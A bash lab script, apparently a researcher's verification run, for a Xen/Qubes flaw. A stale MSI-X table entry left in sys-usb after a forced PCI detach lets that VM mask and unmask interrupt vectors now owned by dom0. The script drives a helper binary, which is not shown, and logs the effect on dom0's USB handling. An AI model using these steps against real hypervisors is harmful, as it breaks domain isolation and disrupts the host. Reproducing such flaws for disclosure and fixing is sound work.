#!/bin/bash
# EXP-U55-ver run 02: stale MSI-X table entry after xl pci-detach -f (old owner sys-usb, new owner dom0)
set -u
L=/srv/e2e/u55v; D0=$L/d0; OUT=$L/logs/run02.log
DEV=0000:00:11.0; GBDF=0000:00:06.0; STALE=15
exec > >(tee -a "$OUT") 2>&1

qmp() { python3 $L/qmp_cmd.py "$1"; }
in_usb() { timeout 120 $D0 "qvm-run --pass-io -u root sys-usb '$1'"; }
dom0_usb_log() {
  timeout 60 $D0 "echo \"dom0 xhci interrupts: \$(grep -E 'xhci' /proc/interrupts | tr -s ' ' | cut -c1-160)\"; dmesg | grep -E 'usb [0-9]+-[0-9]+|xhci_hcd 0000:00:11.0' | tail -n ${1:-6}"
}
xen_state() {
  echo "--- Xen state: $1 ---"
  timeout 120 $D0 'xl dmesg -c >/dev/null; xl debug-key Q; xl debug-key M; xl debug-key i; sleep 2; xl dmesg > /tmp/u55v-keys.txt
    line=$(grep -E "0000:00:11.0" /tmp/u55v-keys.txt | head -n 1); echo "$line"
    irqs=$(echo "$line" | sed -n "s/.*MSIs < \([0-9 ]*\)>.*/\1/p")
    for q in $irqs; do grep -E "MSI-X +$q vec" /tmp/u55v-keys.txt; grep -E "IRQ: *$q vec" /tmp/u55v-keys.txt | cut -c1-170; done'
}

echo "=== EXP-U55-ver run 02: stale msixtbl_entry after xl pci-detach -f; old owner sys-usb, new owner dom0 ==="
echo "L0 host=$(hostname) L0_boot_id=$(cat /proc/sys/kernel/random/boot_id) ksm_run=$(cat /sys/kernel/mm/ksm/run) utc=$(date -u +%FT%TZ)"
for i in $(seq 1 90); do timeout 20 $D0 true 2>/dev/null && break; sleep 10; done
for i in $(seq 1 90); do timeout 30 $D0 'qvm-check --quiet --running sys-usb' 2>/dev/null && break; sleep 10; done
sleep 20
timeout 120 $D0 'echo "dom0_boot_id=$(cat /proc/sys/kernel/random/boot_id)"; rpm -q xen-hypervisor xen-libs xen-hvm-stubdom-linux qubes-core-dom0 libvirt-daemon-driver-libxl; rpm -V xen-hypervisor && echo RPM_V_XEN_HYPERVISOR_CLEAN; xl info | grep -E "^(xen_version|xen_commandline)"; xl list'

echo "=== 1. sys-usb (old owner, attacker is root there): unbind xhci_hcd, bind one vector (entry $STALE) ==="
timeout 120 $D0 'qvm-run --pass-io -u root sys-usb "cat > /root/u55v-stale && chmod +x /root/u55v-stale && sha256sum /root/u55v-stale"' < $L/u55v-stale
in_usb "echo $GBDF > /sys/bus/pci/drivers/xhci_hcd/unbind && echo XHCI_UNBOUND_IN_SYS_USB; /root/u55v-stale setup $GBDF $STALE"
xen_state "sys-usb owns the device, entry $STALE bound"

echo "=== 2. dom0 admin: xl pci-detach -f sys-usb $DEV (sys-usb keeps running) ==="
timeout 180 $D0 "xl pci-detach -f sys-usb $DEV; echo pci_detach_rc=\$?; xl list | grep -E 'sys-usb'; xl pci-assignable-list"
xen_state "after xl pci-detach -f"

echo "=== 3. dom0 takes the device back and binds xhci_hcd ==="
timeout 180 $D0 "xl pci-assignable-remove $DEV; echo assignable_remove_rc=\$?; modprobe xhci_pci; echo $DEV > /sys/bus/pci/drivers/xhci_hcd/bind; echo bind_rc=\$?; sleep 5; lspci -k -s 00:11.0 | grep -E 'driver|USB'"
dom0_usb_log 8
xen_state "dom0 owns and uses the device"

echo "=== 4. baseline: plug a USB tablet into the xHCI (L0 QMP) while nothing is masked ==="
qmp '{"execute":"device_add","arguments":{"driver":"usb-tablet","bus":"ptxhci.0","id":"u55vtab1"}}'
sleep 6; dom0_usb_log 4
qmp '{"execute":"device_del","arguments":{"id":"u55vtab1"}}'
sleep 6; dom0_usb_log 3

echo "=== 5. sys-usb reads vector control of entries 0-2 through its old table address ==="
in_usb "/root/u55v-stale read $GBDF 0 0x3000 0 3"

echo "=== 6. sys-usb writes mask=1 to entries 0-2 through its old table address ==="
in_usb "/root/u55v-stale write $GBDF 0 0x3000 0 3 1"
xen_state "after sys-usb's stale mask write"

echo "=== 7. plug the tablet again while sys-usb holds dom0's vectors masked ==="
qmp '{"execute":"device_add","arguments":{"driver":"usb-tablet","bus":"ptxhci.0","id":"u55vtab2"}}'
sleep 10; dom0_usb_log 4

echo "=== 8. sys-usb writes mask=0 (unmask) to entries 0-2 ==="
in_usb "/root/u55v-stale write $GBDF 0 0x3000 0 3 0"
sleep 6; dom0_usb_log 4
xen_state "after sys-usb's stale unmask write"
qmp '{"execute":"device_del","arguments":{"id":"u55vtab2"}}'
sleep 3
echo "RUN02_DONE $(date -u +%FT%TZ)"
